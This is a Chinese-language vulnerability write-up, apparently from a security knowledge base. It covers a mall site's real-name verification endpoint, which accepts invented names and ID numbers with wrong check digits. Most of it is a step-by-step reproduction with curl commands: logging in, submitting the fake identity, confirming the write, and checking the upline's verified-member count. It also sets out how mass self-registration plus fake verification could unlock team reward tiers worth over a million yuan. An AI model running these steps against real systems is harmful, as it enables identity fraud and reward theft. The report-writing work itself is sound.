# 会员商城 /mobile/member/realsave 实名认证零校验

## 一句话

`POST /mobile/member/realsave` 对未实名账号**零校验**（无 `__token__`、无短信/图形码、无支付密码；不校验姓名真实性；不做身份证号 GB11643 校验位与地区码校验）。服务端唯一校验是「**该证件号是否已入库**」。

提交 `realname=<虚构中文名>&idcard=520102199508123456`（按 GB11643 前 17 位应得校验位 `X`，实给 `6` → 错误）即返：

```
HTTP/1.1 200 OK / 65B
{"code":true,"msg":"实名信息认证成功","url":"/mobile/member/realsave"}
```

随后同一页面翻为 `readonly=true` 并回显伪造值 ⇒ 真实落库，不是回显桩。

## 前置条件

1. **一个未实名的会员账号**。本站注册链可无限自助建号：`GET /signup` 取 `name="__reghash__"`，在同一 PHPSESSID 上停留 **≥2s** 再提交（「操作异常」实为客户端停留时间门），手机号零校验（无短信/图形码）。邀请码必填且直接印在会员首页正文。
2. **登录态**：`Cookie: token`（HS256 JWT）+ `PHPSESSID`。
   - 必须先 `GET /signin` 取**一次性** `__token__`，再 `POST /signin`；否则返回「验证失败，请刷新重试」。
3. **网络必须直连**：`requests.Session().trust_env = False` 或 `curl -sk --noproxy '*'`。走平台 mitm 代理会 TLS EOF / 改写 body → 全假阴性。
4. **提交的证件号不能被他人占用**：服务端只查「是否已入库」（实名与数字银行卡开卡共用同一张全局证件表）。任意形似 18 位号改末位即可复用，无需真实、无需校验位正确。
5. 串行 ≥1.6s。**只在自有账号上跑**——写入不可撤销。

## 复现步骤

### 步骤 0 · 登录取会话（并自证）

```bash
H='https://<host>'; CJ=cj.txt
curl -sk --noproxy '*' -c $CJ "$H/signin" -o s.html
TOK=$(grep -oE 'name="__token__" value="[^"]+"' s.html | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -b $CJ -c $CJ -H 'X-Requested-With: XMLHttpRequest' \
  --data "mobile=<OWN_MOBILE>&password=<OWN_PASS>&__token__=$TOK" "$H/signin"
#  期望 200/56B  {"code":200,"msg":"登陆成功","url":"/index/index"}

curl -sk --noproxy '*' -b $CJ "$H/mobile/member/index" | grep -c '<OWN_MOBILE>'
#  期望 ≥1（正文含本人手机号）—— 不做这步，后面全是假阴性
```

### 步骤 1 · 判分支可达（必须是未实名账号）

```bash
curl -sk --noproxy '*' -b $CJ "$H/mobile/member/realsave" -o rs.html
wc -c rs.html                      # 期望 ≈6500B
grep -c '未完成实名认证' rs.html    # 期望 1
grep -c 'readonly' rs.html         # 期望 0（realname / idcard 两输入框均无 readonly）
```

> 若该账号早已实名，页面约 68B 且只显示「已认证」前置文案，`readonly=true` —— 该分支不可达，不是漏洞不存在，换未实名账号。
> 另：页面内 `upload.render = 0`、`type="file"` 计数 = 0，说明本端点不涉及上传。

### 步骤 2 · 核心写穿（虚构姓名 + 校验位错误号码）

```bash
curl -sk --noproxy '*' -b $CJ -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'realname=<虚构中文名>&idcard=520102199508123456' "$H/mobile/member/realsave"
#  期望 200/65B {"code":true,"msg":"实名信息认证成功","url":"/mobile/member/realsave"}
```

要点：**不传 `__token__`、不传验证码、不传支付密码**；`idcard` 的 GB11643 校验位故意错（`52010219950812345` + 错误位 `6`，正确应为 `X`）。

### 步骤 3 · 落库复核

```bash
curl -sk --noproxy '*' -b $CJ "$H/mobile/member/realsave" -o rs2.html
wc -c rs2.html                            # 期望 ≈6574B（比步骤 1 略大，多了回显值）
grep -oE 'readonly[^ >]*' rs2.html        # 期望命中
grep -oE 'value="(虚构中文名|520102199508123456)"' rs2.html   # 期望两个值都回显
```

### 步骤 4 · 链式收口（用**上级账号**会话，只读）

```bash
# 上级会话 A
curl -sk --noproxy '*' -b cj_up.txt "$H/mobile/myteam/index" | grep -oE '已实名人数[^<]*'
curl -sk --noproxy '*' -b cj_up.txt "$H/mobile/team/index"  | grep -oE '已成功邀请用户[^<]*'
#  写前：邀请人数 21 / 已实名人数 13，行「测试戊 199****0061 未实名」
#  写后：邀请人数 21 / 已实名人数 14，该行变「测试丙二 199****0061 已实名」
#  同账号 /mobile/team/index：当前团队人数 21 不变、已成功邀请用户 13 → 14（两处读数同源）
#  领奖按钮 id16/17 已是 btnget（已领）、id18/19 仍 btnclick（可点）
```

## 判据（缺一不可）

| 判据 | 期望 |
|---|---|
| 核心回显 | `200/65B {"code":true,"msg":"实名信息认证成功"}` |
| 真落库 | 再 GET 同页 `readonly=true` 且 `value=` 回显伪造姓名/证件号 |
| 幂等/不可逆 | 再提交同值或全新值 → `{"code":false,"msg":"身份信息认证通过，请勿重复认证"}`，页面仍 readonly、prefill 保持首次值 |
| 链式生效 | 上级 `/mobile/myteam/index` 的「已实名人数」+1，且该下级行由「未实名」翻「已实名」 |
| 阴性对照 A | 用已被占用的证件号 → `200/26B {"code":0,"msg":"实名信息已存在"}`（证明唯一校验是"是否已入库"） |
| 阴性对照 B | 一个只注册未实名的账号：邀请人数 2 / 已实名人数 0 ⇒ 注册只增「邀请人数」，已实名数只能由 realsave 写入 |

## 影响

- **「已实名人数」是发奖判据**：团队邀请奖励 3/10/20/50 人四档（500 股权+5 万、1200+12 万、2500+25 万、8000+80 万，合计 12200 股权 + 122 万元），以及特批门（「再邀请两位好友实名注册」）共用同一计数。
- **单人即可批量自造**：注册链零手机号验证（≥2s 停留即成功，邀请码印在会员首页正文）+ 本端点一行伪造实名 ⇒ 为任意上级账号稳定 +1「已实名下级」；重复组合即凑满 20/50 人档。
- 定级 high 而非 critical：本轮**已实证**「伪造实名使上级计数真实 +1」（两套互不相关的上级账号各一次），但**未实际领取 20/50 档奖励、未投递特批门写请求**，资金损失最后一步未实测。

## 证伪条件

任一成立即本结论不成立（实测三项均为相反结果）：

- 任一校验位错误的证件号被拒；
- 提交后 `/mobile/member/realsave` 仍显示未实名（readonly 未翻转）；
- 上级「已实名人数」未 +1。

## 失败排查

| 现象 | 原因 |
|---|---|
| `{"code":401,"msg":"请先登录"}` / 302 登录页 | `token` Cookie 丢失、PHPSESSID 换了，或 `__token__` 复用（每次登录都要新取） |
| `{"code":402,"msg":"验证失败，请刷新重试"}` | 登录未带一次性 `__token__` |
| `{"code":0,"msg":"实名信息已存在"}` | 该证件号已被占用（含历史开卡/实名用过的号）→ 改末位重试 |
| `{"code":false,"msg":"身份信息认证通过，请勿重复认证"}` | 该账号已实名，分支不可达，换未实名账号 |
| 页面 68B / 只有「已认证」 | 同上，已是 readonly 态 |
| TLS EOF / 响应变形 / 全程"成功"但页面无变化 | 走了代理 → `trust_env=False` / `--noproxy '*'` |

## 判定技巧（可迁移到同类站点）

- **用"文件不落盘但字段被消费"证伪假阴性**：若同一 multipart 请求里 `file` 字段一个字节都没落盘（可用目录 oracle：`/uploads/<date>/` 前后 404/475B/md5 逐字节相同），而 `realname/idcard` 被真实消费并翻转账号状态，则说明**请求体确被控制器解析**，"文件不落盘"不等于"请求被拒"。
- **用"证件号占用回执"反证唯一校验点**：`{"code":0,"msg":"实名信息已存在"}` 与 `code:true` 两态互斥，直接标定了服务端的校验边界只在"是否已入库"。

## 副作用与纪律

- 站点无回滚入口：写入的虚构身份不可撤销、账号永久 readonly。
- 只读收口：链式证明只读 `/mobile/myteam/index`、`/mobile/team/index`，**不投递** `POST /mobile/team/index`（领奖）与特批门写请求。
- 全程零领奖、零提现、零转账、零资金变动、不改他人数据。

## 相关条目

- 自助注册（邀请码硬门 + 2s 停留门）：知识库 `/signup` 注册条目（同站）。
- 团队奖励领取写端点零 CSRF：`szcp5w-mobile-team-index-claim-no-csrf-tier-reward`（本条的"下游"，本缺陷为其门槛输入侧）。
- 数字银行卡开卡零 KYC（同一张全局证件表）：`szcp5w-mobile-wallet-apply-zero-token-zero-kyc-fake-idcard`。